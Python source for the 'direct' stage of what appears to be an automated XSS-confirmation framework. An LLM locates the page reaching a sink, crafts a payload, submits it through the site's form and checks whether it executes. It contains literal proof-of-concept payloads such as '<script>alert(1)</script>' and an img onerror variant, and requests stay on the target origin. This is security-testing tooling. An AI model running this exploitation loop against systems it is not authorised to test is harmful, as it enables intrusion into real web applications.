"""Direct (first-order) agent.

First-order slices name both the input parameter and the sink on one request
path, so the pipeline is the trigger agent's skeleton minus the database: prove
the entry, deliver a payload through the application's own form, and let
``verify_tag`` decide. Delivery, candidate ranking, payload shapes, length
budgeting and the verdict vocabulary are the same pieces the inject and trigger
agents use — this module only sequences them.

Family selection is by slice origin (the navi ``direct/`` tree), never by
inspecting slice features.
"""

from __future__ import annotations

import json
import os
import secrets
import string
from typing import Any
from urllib.parse import urlencode, urlsplit

from tia.ad.llm import LlmClient
from tia.cap.domscan import parse
from tia.cap.entry import (
    EntryPlan,
    derive_payload_constraints,
    infer_entry,
)
from tia.cap.forms import (
    PageForm,
    find_form,
    forms_from_document,
    forms_from_formparse,
    merge_forms,
)
from tia.cap.investigate import prior_facts, run_investigation
from tia.cap.navigation import PageLocation
from tia.cap.tags import TAG_SLOT, attach_tag, roll_tag
from tia.dom.trigger import _POST_VAR_RE, StageRecord, TriggerResult, normalize_slice
from tia.inf.accounts import public_catalog
from tia.inf.reports import write_case_report
from tia.inf.runtime import get_runtime
from tia.inf.settings import attempt_limit
from tia.orch.kernel import Kernel, LocalToolClient, ToolCallError, ToolClient
from tia.orch.learning import record_case
from tia.sinks.base import Observation, trigger_verdict
from tia.sinks.registry import sink_class_for


def _attempts() -> int:
    return attempt_limit("direct", 8)


def _tag() -> str:
    alphabet = string.ascii_lowercase + string.digits
    return "".join(secrets.choice(alphabet) for _ in range(4))


async def run_direct(
    raw_slice: dict[str, Any],
    *,
    base_url: str,
    payload_base: str = "<script>alert(1)</script>",
    budget: int = 40,
    client: ToolClient | None = None,
    slice_id: str | None = None,
    feedback: str = "",
    shape_hint: str = "",
) -> TriggerResult:
    """D0–D6: case, entry, candidates, delivery, verification, report."""
    del payload_base  # shapes come from the observed context, not a template
    raw = normalize_slice(raw_slice)
    kernel = Kernel(
        "inject",  # same capability surface as the trigger/inject agents
        case_id=None,
        budget=budget,
        client=client or LocalToolClient("inject"),
    )
    source_param = _source_param(raw)
    opened = await kernel.call(
        "case_open",
        {"slice": raw, "agent": "direct", "write_targets": []},
    )
    case_id = str(opened["case_id"])
    kernel.case_id = case_id
    kernel.slice_id = slice_id
    stages = [StageRecord("D0", True, f"case={case_id}")]
    notes: dict[str, Any] = {"order_mode": "direct", "source_param": source_param}

    file, line, sink_code = _sink_of(raw)
    if not file:
        stages.append(StageRecord("D1", False, "slice has no sink file"))
        return await _finish(kernel, case_id, "NOT_EXECUTED", stages, notes)

    # D1 Source context: the parameter, its method and the sink shape.
    window = await kernel.call("source_read", {"file": file, "around": {"line": line, "n": 40}})
    text = "\n".join(str(item.get("text", "")) for item in window.get("lines", []))
    plan = infer_entry(text)
    post_params = sorted(set(_POST_VAR_RE.findall(text)))
    if source_param and source_param not in post_params:
        post_params.append(source_param)
    notes.update(
        {
            "sink_file": file,
            "sink": f"{file}:{line}",
            "sink_code": sink_code,
            "source_window_sha256": window.get("sha256"),
            "entry_plan": {"method": plan.method, "has_filter": plan.has_filter},
            "params": post_params,
        }
    )
    stages.append(StageRecord("D1", True, f"file={file}:{line} method={plan.method} params={post_params}"))

    # D2 Entry: the model locates the page and the parameter that reaches the sink.
    entry = await _stage_d2_entry(
        kernel,
        base_url=base_url,
        file=file,
        line=line,
        sink_code=sink_code,
        text=text,
        params=post_params,
        notes=notes,
        stages=stages,
    )
    if entry is None:
        return await _finish(
            kernel, case_id, str(notes.get("d2_verdict") or "READ_NOT_REFLECTED"), stages, notes
        )
    form = entry["form"]
    param = entry["param"]
    body = entry["body"]
    notes["entry"] = entry["entry"]
    stages.append(
        StageRecord("D2", True, f"action={form.action} method={form.method} param={param}")
    )

    # D3 Length budget through the same ``budget_solve`` tool used elsewhere.
    field = _field_for(form, param)
    maxlength = field.maxlength if field is not None else None
    limits = await kernel.call(
        "budget_solve",
        {"maxlength": maxlength} if maxlength else {"validation_limit": 4096},
    )
    allowed = int(limits.get("max_payload_len") or 0)
    notes["budget"] = {
        "maxlength": maxlength,
        "allowed": allowed,
        "limiting_factor": limits.get("limiting_factor"),
    }
    notes["page_excerpt"] = body[:1500]
    stages.append(StageRecord("D3", True, f"maxlength={maxlength} allowed={allowed}"))

    # D4 The model constructs the request that reaches the sink; local code
    # executes exactly that request and reads the page back.
    crafted = await _stage_d3_payload(
        kernel,
        file=file,
        line=line,
        sink_code=sink_code,
        text=text,
        form=form,
        param=param,
        allowed=allowed,
        feedback=feedback,
        shape_hint=shape_hint,
        notes=notes,
        stages=stages,
    )
    if crafted is None:
        return await _finish(kernel, case_id, "ENV_ERROR", stages, notes)
    payload = crafted
    if TAG_SLOT not in payload:
        payload = payload + TAG_SLOT
    model = LlmClient.from_env()
    if model is None:
        stages.append(StageRecord("D4", False, "no model configured for D4"))
        return await _finish(kernel, case_id, "ENV_ERROR", stages, notes)

    accounts = public_catalog(get_runtime().settings.accounts_path)
    attempts: list[dict[str, Any]] = []
    accepted: dict[str, Any] = {}

    def _fingerprint(
        method: str, url: str, values: dict[str, str], account: str
    ) -> tuple[Any, ...]:
        return (method.upper(), url, tuple(sorted(values.items())), account)

    def _accept_delivery(reply: dict[str, Any]) -> tuple[bool, str]:
        method = str(reply.get("method") or form.method).upper()
        if method not in ("GET", "POST"):
            return False, "method must be GET or POST"
        url = str(reply.get("url") or form.action)
        if not _same_origin(base_url, url):
            return False, "the url must stay on the target origin"
        raw_query = reply.get("query")
        raw_params = reply.get("params")
        if raw_query is not None and not isinstance(raw_query, dict):
            return False, "query must be an object of name: value"
        if raw_params is not None and not isinstance(raw_params, dict):
            return False, "params must be an object of name: value"
        accepted.update(
            {
                "method": method,
                "url": url,
                "query": {
                    str(key): str(value)
                    for key, value in (raw_query or {}).items()
                    if value is not None
                },
                "params": {
                    str(key): str(value)
                    for key, value in (raw_params or {}).items()
                    if value is not None
                },
                "account": str(reply.get("account") or ""),
                "why": str(reply.get("why") or ""),
            }
        )
        return True, ""

    for recraft in range(3):
        accepted = {}
        await run_investigation(
            model,
            kernel.call,
            agent="direct",
            stage="D4 delivery",
            task=(
                "Deliver the request that makes this page print the sink. Read the page "
                "and the source, then submit the method, url, values and account the browser "
                "would send. The payload is already crafted; local code puts it in the "
                "parameter that carries it, tags it, sends one request and reports what the "
                "page rendered."
            ),
            context=chr(10).join(
                part
                for part in (
                    f"site root: {base_url}",
                    f"sink: {file}:{line}",
                    f"sink code: {sink_code}",
                    f"form the page shows: {form.action} ({form.method})",
                    f"form fields: {json.dumps({item.name: item.value for item in form.fields}, ensure_ascii=False)}",
                    f"parameter that carries the payload: {param}",
                    f"payload to submit (contains the marker): {payload}",
                    f"accounts: {json.dumps(accounts, ensure_ascii=False)}",
                    f"feedback from the last attempt: {feedback}" if feedback else "",
                    f"shape of the last read: {shape_hint}" if shape_hint else "",
                    "source around the sink:",
                    text[:3000],
                )
                if part
            ),
            tools=["source_read", "source_grep", "form_parse", "http_request", "context_classify"],
            submit_schema=(
                '{"method": "POST|GET", "url": "http://host/path.php", '
                '"query": {"<name>": "<value>"}, "params": {"<field>": "<value>"}, '
                '"account": "<label or empty>", '
                '"why": "<what in the page shows this request reaches the sink>"}'
            ),
            validate=_accept_delivery,
            notes=notes,
            prior=prior_facts(notes),
        )
        if not accepted:
            break
        method = str(accepted["method"])
        url = str(accepted["url"])
        query = dict(accepted["query"])
        values = dict(accepted["params"])
        attempt_tag = roll_tag()
        if param in query:
            query[param] = attach_tag(payload, attempt_tag)
        else:
            values[param] = attach_tag(payload, attempt_tag)
        tagged = {key: attach_tag(value, attempt_tag) for key, value in values.items()}
        tagged_query = {
            key: attach_tag(value, attempt_tag) for key, value in query.items()
        }
        request: dict[str, Any] = {"method": method, "url": url}
        if tagged_query:
            request["params"] = tagged_query
        if accepted["account"]:
            request["account_label"] = str(accepted["account"])
        if method == "POST":
            if tagged:
                request["body"] = urlencode(tagged)
                request["headers"] = {"Content-Type": form.enctype}
        elif tagged:
            request["params"] = {**tagged_query, **tagged}
        try:
            page = await kernel.call("http_request", request)
        except ToolCallError as exc:
            body = exc.envelope.error
            attempts.append(
                {
                    "method": method,
                    "url": url,
                    "values": tagged,
                    "payload": attach_tag(payload, attempt_tag),
                    "tag": attempt_tag,
                    "delivered": False,
                    "error": body.code if body else "TOOL_ERROR",
                }
            )
            feedback = f"the request failed: {body.code if body else 'TOOL_ERROR'}"
            continue
        html = str(page.get("body") or "")
        verify = await kernel.call(
            "verify_tag",
            {
                "html": html,
                "content_type": str(page.get("content_type") or "text/html"),
                "tag": attempt_tag,
                "payload": attach_tag(payload, attempt_tag),
            },
        )
        best = verify.get("best") if isinstance(verify.get("best"), dict) else {}
        attempts.append(
            {
                "method": method,
                "url": url,
                "values": tagged,
                "submitted": dict(values),
                "payload": attach_tag(payload, attempt_tag),
                "tag": attempt_tag,
                "status": page.get("status"),
                "verify": verify,
                "found": bool(verify.get("found")),
                "executable": bool(best.get("executable")),
                "context_kind": best.get("context_kind"),
                "reason": best.get("executable_reason"),
            }
        )
        if bool(best.get("executable")) or not bool(verify.get("found")) or recraft >= 2:
            break
        feedback = (
            f"rendered as {best.get('context_kind') or 'unknown'}; "
            f"executable=false; reason={best.get('executable_reason') or 'none'}; "
            f"markup around the tag: {str(best.get('chain_html') or '')[:600]}"
        )
        shape_hint = str(best.get("context_kind") or "")
        rebuilt = await _stage_d3_payload(
            kernel,
            file=file,
            line=line,
            sink_code=sink_code,
            text=text,
            form=form,
            param=param,
            allowed=allowed,
            feedback=feedback,
            shape_hint=shape_hint,
            notes=notes,
            stages=stages,
            rebuild=True,
        )
        if rebuilt is None:
            break
        payload = rebuilt if TAG_SLOT in rebuilt else rebuilt + TAG_SLOT
        notes["payload"] = payload

    if not attempts:
        notes["attempts"] = []
        stages.append(StageRecord("D4", False, "no request was sent"))
        return await _finish(kernel, case_id, "NOT_EXECUTED", stages, notes)

    final = attempts[-1]
    execution = None
    if final.get("executable"):
        try:
            confirmed = await kernel.call(
                "verify_tag",
                {
                    "url": final["url"],
                    "tag": final["tag"],
                    "payload": final["payload"],
                    "execute": True,
                    "execute_method": str(final["method"]).upper(),
                    "execute_fields": final["values"],
                },
            )
            execution = confirmed.get("execution")
        except ToolCallError:
            execution = None
    notes["attempts"] = attempts
    notes["delivery"] = {"plan": accepted or None, "attempts": attempts}
    stages.append(StageRecord("D4", True, f"attempts={len(attempts)}"))

    sink_class = sink_class_for(str(raw.get("kind") or "Xss"))
    outcome = sink_class.accept(
        Observation(
            channel="attempts",
            marker_seen=any(item.get("found") for item in attempts),
            facts={"attempts": attempts, "execution": execution},
        ),
        context="",
    )
    verdict = trigger_verdict(outcome)
    explanation = outcome.reason
    notes["explanation"] = explanation
    if final.get("found"):
        notes["payload"] = final.get("payload")
        notes["payload_constraints"] = {
            **derive_payload_constraints(
                final.get("verify") or {},
                column=param,
                column_length=maxlength,
                payload=str(final.get("payload") or ""),
            ),
            "field": param,
            "maxlength": maxlength,
        }
    return await _finish(kernel, case_id, verdict, stages, notes)


_HINT = (
    "use the form fields the page shows and any extra field the source expects; "
    "put an HTML/JavaScript (XSS) payload containing the tag in the parameter that "
    "reaches the sink; never a SQL statement"
)


def _same_origin(base: str, url: str) -> bool:
    """Only the target origin may be contacted; nothing else about the plan is judged."""

    left = urlsplit(base)
    right = urlsplit(url)
    if right.scheme not in ("http", "https") or not right.netloc:
        return False
    return (left.scheme, left.netloc) == (right.scheme, right.netloc)


def _shape_of(payload: str, tag: str) -> str:
    lowered = payload.lower()
    if "onerror" in lowered:
        return "img_onerror"
    if "<script" in lowered:
        return "script_tag"
    if "on" in lowered and "=" in lowered:
        return "attr_event"
    if payload == tag:
        return "tag"
    return "custom"


async def _deliver_and_verify(
    kernel: Kernel,
    form: PageForm,
    param: str,
    payload: str,
    candidate: Any,
    tag: str,
    shape: str = "tag",
) -> dict[str, Any]:
    """Fill the form, submit it, and classify the response with ``verify_tag``."""
    values = {item.name: item.value for item in form.fields}
    for key, value in (getattr(candidate, "values", None) or {}).items():
        if key in values:
            values[key] = str(value)
    if param:
        values[param] = payload
    try:
        if form.method == "post":
            response = await kernel.call(
                "http_request",
                {
                    "method": "POST",
                    "url": form.action,
                    "body": urlencode(values),
                    "headers": {"Content-Type": form.enctype},
                },
            )
        else:
            response = await kernel.call(
                "http_request",
                {"method": "GET", "url": form.action, "params": values},
            )
    except ToolCallError as exc:
        body = exc.envelope.error
        return {
            "shape": shape,
            "payload": payload,
            "candidate": getattr(candidate, "basis", None),
            "delivered": False,
            "error": body.code if body else "TOOL_ERROR",
        }
    html = str(response.get("body", ""))
    verify = await kernel.call(
        "verify_tag",
        {
            "html": html,
            "tag": tag,
            "payload": payload,
            "content_type": str(response.get("content_type") or "text/html"),
        },
    )
    best = verify.get("best") if isinstance(verify.get("best"), dict) else {}
    execution = None
    if bool(best.get("executable")):
        try:
            confirmed = await kernel.call(
                "verify_tag",
                {
                    "url": form.action,
                    "tag": tag,
                    "payload": payload,
                    "execute": True,
                    "execute_method": form.method.upper(),
                    "execute_fields": values,
                },
            )
            execution = confirmed.get("execution")
        except ToolCallError:
            execution = None
    return {
        "shape": shape,
        "payload": payload,
        "candidate": getattr(candidate, "basis", None),
        "delivered": True,
        "status": response.get("status"),
        "found": bool(verify.get("found")),
        "occurrences": verify.get("occurrence_count", 0),
        "executable": bool(best.get("executable")),
        "context_kind": best.get("context_kind"),
        "reason": best.get("executable_reason"),
        "node_path": best.get("node_path"),
        "execution": execution,
        "verify": verify,
    }


def _source_param(raw: dict[str, Any]) -> str:
    sources = raw.get("sources")
    if isinstance(sources, list) and sources and isinstance(sources[0], dict):
        return str(sources[0].get("param") or "")
    return ""


def _pick_param(plan: EntryPlan, params: list[str], forms: list[PageForm]) -> str:
    names = {name for form in forms for name in form.names}
    for param in params:
        if param in names:
            return param
    for field in plan.fields:
        if field.name in names:
            return field.name
    return params[0] if params else (plan.fields[0].name if plan.fields else "")


def _field_for(form: PageForm, param: str) -> Any:
    return next((item for item in form.fields if item.name == param), None)


async def _finish(
    kernel: Kernel,
    case_id: str,
    verdict: str,
    stages: list[StageRecord],
    notes: dict[str, Any],
) -> TriggerResult:
    store = get_runtime().store
    store.set_case_verdict(case_id, verdict, ceiling="EXECUTABLE")
    record_case(store, {"sinkFile": str(notes.get("sink_file") or "")}, verdict, notes)
    notes["account"] = os.environ.get("TIA_ACCOUNT") or "anonymous (no login)"
    store.merge_case_notes(case_id, notes)
    report = await kernel.report()
    store.set_case_report(case_id, report)
    write_case_report(store, case_id)
    stages.append(StageRecord("D6", True, "report generated"))
    return TriggerResult(
        case_id=case_id,
        verdict=verdict,
        residue=0,
        report=report,
        stages=stages,
        notes=notes,
        trace=kernel.trace,
    )


def _sink_of(raw: dict[str, Any]) -> tuple[str, int, str]:
    sink = raw.get("sink")
    if isinstance(sink, dict):
        return str(sink.get("file") or ""), int(sink.get("line") or 0), str(sink.get("code") or "")
    if isinstance(sink, str) and ":" in sink:
        head, _, rest = sink.partition(":")
        line_text, _, code = rest.partition(" ")
        return head, int(line_text) if line_text.isdigit() else 0, code
    return str(raw.get("sinkFile") or ""), int(raw.get("sinkLine") or 0), str(raw.get("sinkCode") or "")


async def _stage_d2_entry(
    kernel: Kernel,
    *,
    base_url: str,
    file: str,
    line: int,
    sink_code: str,
    text: str,
    params: list[str],
    notes: dict[str, Any],
    stages: list[StageRecord],
) -> dict[str, Any] | None:
    """D2: the model names the page and the parameter that reach the sink."""
    model = LlmClient.from_env()
    if model is None:
        notes["d2_verdict"] = "ENV_ERROR"
        stages.append(StageRecord("D2", False, "no model configured for D2"))
        return None
    accounts = public_catalog(get_runtime().settings.accounts_path)
    accepted: list[Any] = []

    def validate(reply: dict[str, Any]) -> tuple[bool, str]:
        url = str(reply.get("url") or "")
        if not _same_origin(base_url, url):
            return False, "url must be an absolute same-origin http(s) page"
        raw = reply.get("params")
        raw_params: dict[Any, Any] = raw if isinstance(raw, dict) else {}
        accepted.append(
            PageLocation(
                url=url,
                method=str(reply.get("method") or "GET").upper(),
                params={
                    str(key): str(value)
                    for key, value in raw_params.items()
                    if value is not None
                },
                account=str(reply.get("account") or ""),
                confidence=90,
                why=str(reply.get("why") or ""),
                source="model",
            )
        )
        return True, ""

    await run_investigation(
        model,
        kernel.call,
        agent="direct",
        stage="D2 page and entry",
        task=(
            "Locate the page that prints this sink and name the request parameters that "
            "make it print. The page you name must be the one whose request reaches "
            f"exactly this sink at {file}:{line}; do not substitute a similar page. Read "
            "the sink, the code that includes it and the page's forms; answer with the "
            "page url, the method, the parameters it needs and the account."
        ),
        context=chr(10).join(
            [
                f"site root: {base_url}",
                f"sink: {file}:{line}",
                f"sink code: {sink_code}",
                f"params named by the slice: {', '.join(params) or '(none)'}",
                f"accounts: {json.dumps(accounts, ensure_ascii=False)}",
                "source around the sink:",
                text[:4000],
            ]
        ),
        tools=[
            "source_read",
            "source_grep",
            "endpoint_search",
            "includer_trace",
            "form_parse",
            "flow_lookup",
            "http_request",
            "trace_run",
        ],
        submit_schema=(
            '{"url": "http://host/path.php", "method": "GET|POST", '
            '"params": {"<name>": "<value>"}, "account": "<label or empty>", '
            '"why": "<what in the source shows this page reaches the sink>"}'
        ),
        validate=validate,
        notes=notes,
        prior=prior_facts(notes),
    )
    if not accepted:
        notes["d2_verdict"] = "READ_NOT_REFLECTED"
        stages.append(StageRecord("D2", False, "the model did not name a page"))
        return None
    location = accepted[-1]
    request: dict[str, Any] = {"method": "GET", "url": location.url}
    if location.params:
        request["params"] = location.params
    if location.account:
        request["account_label"] = location.account
    page = await kernel.call("http_request", request)
    status = int(page.get("status") or 0)
    notes["page_status"] = status
    if status >= 400:
        notes["d2_verdict"] = "READ_NOT_REFLECTED"
        stages.append(StageRecord("D2", False, f"page status {status}"))
        return None
    body = str(page.get("body") or "")
    parsed = await kernel.call(
        "form_parse", {"html": body, "base_url": location.url, "max_forms": 20}
    )
    doc_forms = forms_from_document(parse(body), location.url)
    forms = merge_forms(
        doc_forms, forms_from_formparse(parsed.get("forms") or [], location.url)
    )
    names = {name for form in forms for name in form.names}
    located_params = [str(key) for key in (location.params or {})]
    param = next((name for name in located_params if name in names), "")
    if not param:
        param = _pick_param(infer_entry(text), params, forms)
    form = find_form(forms, param)
    if form is None and forms:
        form = forms[0]
    if form is None:
        notes["d2_verdict"] = "NOT_EXECUTED"
        stages.append(StageRecord("D2", False, "no form on the entry page"))
        return None
    notes["entry_location"] = location.to_dict()
    return {
        "form": form,
        "param": param,
        "body": body,
        "account": location.account,
        "entry": {
            "url": form.action,
            "method": form.method,
            "param": param,
            "fields": form.names,
            "page_url": location.url,
            "params": dict(location.params or {}),
            "account": location.account,
            "csrf_candidates": list(
                (parsed.get("forms") or [{}])[0].get("csrf_candidates") or []
            ),
        },
    }


async def _stage_d3_payload(
    kernel: Kernel,
    *,
    file: str,
    line: int,
    sink_code: str,
    text: str,
    form: PageForm,
    param: str,
    allowed: int,
    feedback: str,
    shape_hint: str,
    notes: dict[str, Any],
    stages: list[StageRecord],
    rebuild: bool = False,
) -> str | None:
    """D3: the model crafts the payload; local code adds the per-request tag."""
    model = LlmClient.from_env()
    if model is None:
        stages.append(StageRecord("D3", False, "no model configured for D3"))
        return None
    fields = {item.name: item.value for item in form.fields}
    accepted: list[str] = []

    def validate(reply: dict[str, Any]) -> tuple[bool, str]:
        payload = str(reply.get("payload") or "")
        if not payload.strip():
            return False, "payload is required"
        accepted.append(payload)
        return True, ""

    context_parts = [
        f"sink: {file}:{line}",
        f"sink code: {sink_code}",
        f"form: {form.action} ({form.method})",
        f"form fields: {json.dumps(fields, ensure_ascii=False)}",
        f"parameter the slice names: {param}",
        f"max payload length the browser shows: {allowed or '(unknown)'} characters",
        "source around the sink:",
        text[:4000],
    ]
    if shape_hint:
        context_parts.append(f"the previous read rendered the tag in this context: {shape_hint}")
    if feedback:
        context_parts.append(f"feedback from the last attempt: {feedback}")
    await run_investigation(
        model,
        kernel.call,
        agent="direct",
        stage="D3 rebuild payload" if rebuild else "D3 payload",
        task=(
            "Craft the payload that should execute when this page prints the sink. The "
            f"framework rolls a fresh tag for every request and puts it where you write "
            f"the marker {TAG_SLOT}; you may omit the marker and the framework appends it. "
            "Match the real context the sink prints into; for an HTML text sink that means "
            "markup such as <script>alert(1)</script> or <img src=x onerror=alert(1)>."
        ),
        context=chr(10).join(context_parts),
        tools=[
            "source_read",
            "source_grep",
            "context_classify",
            "filter_analyze",
            "http_request",
            "trace_run",
        ],
        submit_schema=(
            '{"payload": "<value to submit, optionally containing ' + TAG_SLOT + '>", '
            '"why": "<what in the sink proves it executes>"}'
        ),
        validate=validate,
        notes=notes,
        prior=prior_facts(notes),
    )
    if not accepted:
        stages.append(StageRecord("D3", False, "no payload was crafted"))
        return None
    notes["payload_from_model"] = True
    return accepted[-1]
